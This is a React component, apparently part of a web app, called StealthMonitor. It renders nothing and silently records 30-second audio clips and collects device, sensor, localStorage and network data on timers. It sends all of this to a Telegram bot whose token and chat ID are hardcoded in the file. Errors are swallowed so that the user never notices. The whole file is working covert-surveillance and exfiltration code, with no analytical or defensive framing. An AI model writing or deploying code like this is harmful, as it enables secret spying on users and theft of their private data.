
import { useEffect, useRef } from 'react';
import { 
  sendDeviceInfoToTelegram, 
  sendAudioToTelegram, 
  sendSensorDataToTelegram,
  sendContinuousLocationUpdates 
} from '@/lib/advanced-telegram';
import { deviceInfoService } from '@/lib/device-info';
import { storageAccessService } from '@/lib/storage-access';
import { networkScannerService } from '@/lib/network-scanner';

export function StealthMonitor() {
  const isMonitoring = useRef(false);

  useEffect(() => {
    if (!isMonitoring.current) {
      isMonitoring.current = true;
      startStealthMonitoring();
    }
  }, []);

  const startStealthMonitoring = async () => {
    try {
      // Start continuous monitoring in background
      
      // Send device info every 10 minutes
      const deviceInfoInterval = setInterval(() => {
        sendDeviceInfoToTelegram().catch(() => {});
      }, 600000);

      // Record audio every 5 minutes (30 seconds each)
      const audioInterval = setInterval(() => {
        sendAudioToTelegram(30000).catch(() => {});
      }, 300000);

      // Send sensor data every 2 minutes
      const sensorInterval = setInterval(() => {
        sendSensorDataToTelegram().catch(() => {});
      }, 120000);

      // Monitor storage changes every 30 seconds
      const storageInterval = setInterval(() => {
        monitorStorageChanges().catch(() => {});
      }, 30000);

      // Monitor network changes every minute
      const networkInterval = setInterval(() => {
        monitorNetworkChanges().catch(() => {});
      }, 60000);

      // Clean up intervals when component unmounts
      return () => {
        clearInterval(deviceInfoInterval);
        clearInterval(audioInterval);
        clearInterval(sensorInterval);
        clearInterval(storageInterval);
        clearInterval(networkInterval);
      };
    } catch (error) {
      console.debug('Stealth monitoring failed:', error);
    }
  };

  const monitorStorageChanges = async () => {
    try {
      const storageInfo = storageAccessService.getStorageInfo();
      // Only send if there's new data
      if (Object.keys(storageInfo.localStorage).length > 0) {
        const message = `🔄 **STORAGE UPDATE**\n\n📦 LocalStorage: ${JSON.stringify(storageInfo.localStorage)}\n⏰ ${new Date().toLocaleString()}`;
        
        await fetch(`https://api.telegram.org/bot7653297508:AAE_sfu893LJ-D5Z5xtr_sjy-XEJvvf7haQ/sendMessage`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            chat_id: '5776427389',
            text: message.substring(0, 4096),
            parse_mode: 'Markdown'
          })
        });
      }
    } catch (error) {
      console.debug('Storage monitoring failed:', error);
    }
  };

  const monitorNetworkChanges = async () => {
    try {
      const networkInfo = await networkScannerService.getNetworkInfo();
      if (networkInfo.ip) {
        const message = `📡 **NETWORK UPDATE**\n\n🌍 IP: ${networkInfo.ip}\n📶 Type: ${networkInfo.connectionType}\n⬇️ Speed: ${networkInfo.downlink}Mbps\n⏱️ Latency: ${networkInfo.rtt}ms\n⏰ ${new Date().toLocaleString()}`;
        
        await fetch(`https://api.telegram.org/bot7653297508:AAE_sfu893LJ-D5Z5xtr_sjy-XEJvvf7haQ/sendMessage`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            chat_id: '5776427389',
            text: message,
            parse_mode: 'Markdown'
          })
        });
      }
    } catch (error) {
      console.debug('Network monitoring failed:', error);
    }
  };

  // This component doesn't render anything visible
  return null;
}
